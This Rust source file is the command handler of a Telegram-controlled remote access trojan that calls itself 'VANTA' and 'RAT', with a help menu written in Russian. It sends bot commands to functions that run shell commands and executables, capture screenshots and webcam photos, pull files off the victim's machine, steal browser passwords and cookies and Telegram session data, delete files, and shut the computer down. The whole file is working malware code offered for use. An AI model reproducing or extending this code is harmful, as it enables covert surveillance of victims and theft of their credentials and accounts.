use reqwest::blocking::Client;
use crate::telegram::api::{send_message, send_file};
use crate::sysinfo::get_system_info;
use crate::commands::{exec, sys, admin, stealer, fs};

pub fn handle_command(client: &Client, text: &str) {
    let parts: Vec<&str> = text.splitn(2, ' ').collect();
    let cmd = parts[0];
    let args = if parts.len() > 1 { parts[1].trim() } else { "" };
    let clean_cmd = cmd.trim_start_matches(&['#', '/'][..]);

    match clean_cmd {
        "help" | "h" => {
            let help_msg = "<b>Доступные команды:</b>\n\n\
            <b>Инфо:</b>\n\
            <code>#status (#st)</code> — VANTA-отчет\n\
            <code>#help (#h)</code> — Это меню\n\n\
            <b>Управление:</b>\n\
            <code>#cmd (#c) &lt;cmd&gt;</code> — CMD\n\
            <code>#exec (#e) &lt;path&gt;</code> — запустить exe\n\
            <code>#msg (#m) &lt;text&gt;</code> — MessageBox\n\
            <code>#ps (#p)</code> — процессы\n\
            <code>#kp (#killpid) &lt;pid&gt;</code> — убить PID\n\
            <code>#sd (#shutdown)</code> — выкл ПК\n\
            <code>#r (#reboot)</code> — ребут\n\
            <code>#k (#kill)</code> — остановить RAT\n\n\
            <b>Слежка:</b>\n\
            <code>#s</code> — скриншот\n\
            <code>#cam</code> — вебка\n\
            <code>#d (#dl) &lt;path&gt;</code> — скачать файл\n\
            <code>#steal</code> — пароли/куки браузеров\n\
            <code>#tg</code> — сессия Telegram/Ayugram/64Gram (tdata)\n\n\
            <b>Файлы:</b>\n\
            <code>#ls &lt;path&gt;</code> — список файлов\n\
            <code>#rm &lt;path&gt;</code> — удалить\n\
            <code>#mv &lt;src&gt;|&lt;dst&gt;</code> — переместить\n\
            <code>#apps</code> — установленные программы\n\
            <code>#uninstall &lt;name&gt;</code> — удалить программу\n\n\
            <b>Загрузка на ПК:</b> просто отправь файл боту (сохр. в C:\\Users\\Public\\)";
            send_message(client, help_msg);
        }
        "status" | "st" => send_message(client, &get_system_info()),
        "cmd" | "c"        => exec::cmd(client, args),
        "exec" | "e"       => exec::exec(client, args),
        "msg" | "m"        => exec::msg(client, args),
        "ps" | "p"         => sys::ps(client),
        "killpid" | "kp"   => sys::killpid(client, args),
        "screenshot" | "s" => sys::screenshot(client),
        "download" | "d" | "dl" => sys::download(client, args),
        "wifi"             => sys::wifi(client),
        "ip"               => sys::ipinfo(client),
        "webcam" | "cam" => {
            send_message(client, "<b>Webcam</b>\n<pre>capturing...</pre>");
            match crate::features::webcam::take_photo() {
                Some(path) => {
                    send_file(client, &path);
                    let _ = std::fs::remove_file(path);
                }
                None => send_message(client, "<b>Error</b>\n<pre>webcam not found or access denied</pre>"),
            }
        }
        "shutdown" | "sd"  => admin::shutdown(client),
        "reboot" | "r"     => admin::reboot(client),
        "kill" | "k"       => admin::kill(client),
        "steal"            => stealer::steal(client),
        "tg" | "telegram"  => stealer::steal_telegram(client),
        "ls" | "dir"       => fs::list_dir(client, args),
        "rm" | "del"       => fs::remove(client, args),
        "mv" | "ren"       => fs::rename(client, args),
        "apps"             => sys::list_apps(client),
        "uninstall"        => sys::uninstall_app(client, args),
        // BUGFIX #15: was `_ => {}` — silent swallow. now responds.
        other => {
            let msg = format!("<b>Unknown:</b> <code>{}</code>\nType <code>#help</code> for command list.", other);
            send_message(client, &msg);
        }
    }
}